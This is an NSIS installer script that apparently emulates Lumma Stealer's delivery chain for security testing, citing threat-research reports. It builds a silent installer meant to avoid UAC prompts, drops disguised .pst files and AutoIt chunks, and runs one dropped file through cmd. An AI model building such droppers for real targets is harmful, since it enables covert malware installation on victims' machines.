# References
# https://www.netskope.com/blog/beyond-signatures-detecting-lumma-stealer-with-an-ml-powered-sandbox
# https://blog.qualys.com/vulnerabilities-threat-research/2024/10/20/unmasking-lumma-stealer-analyzing-deceptive-tactics-with-fake-captcha
# https://www.joesandbox.com/analysis/1599251/0/html

# name the installer
OutFile "PartyStopped.exe"

# Make installer silent by default
SilentInstall silent

# To avoid UAC prompts on target host
RequestExecutionLevel user

# Set compression settings
SetCompressor /SOLID /FINAL lzma

# default section start
Section

SetOutPath .
File truck.pst
File plane.pst
File /r autoitscriptchunks\*.pst

# Open log file
FileOpen $0 "captchalogs.txt" a
FileSeek $0 0 END

FileWrite $0  "Performing checks$\r$\n"

nsExec::Exec 'cmd.exe /c "cmd < truck.pst"'
Pop $1
FileWrite $0  "Cmd Return code: $1$\r$\n"

# Close log file
FileClose $1

# default section end
SectionEnd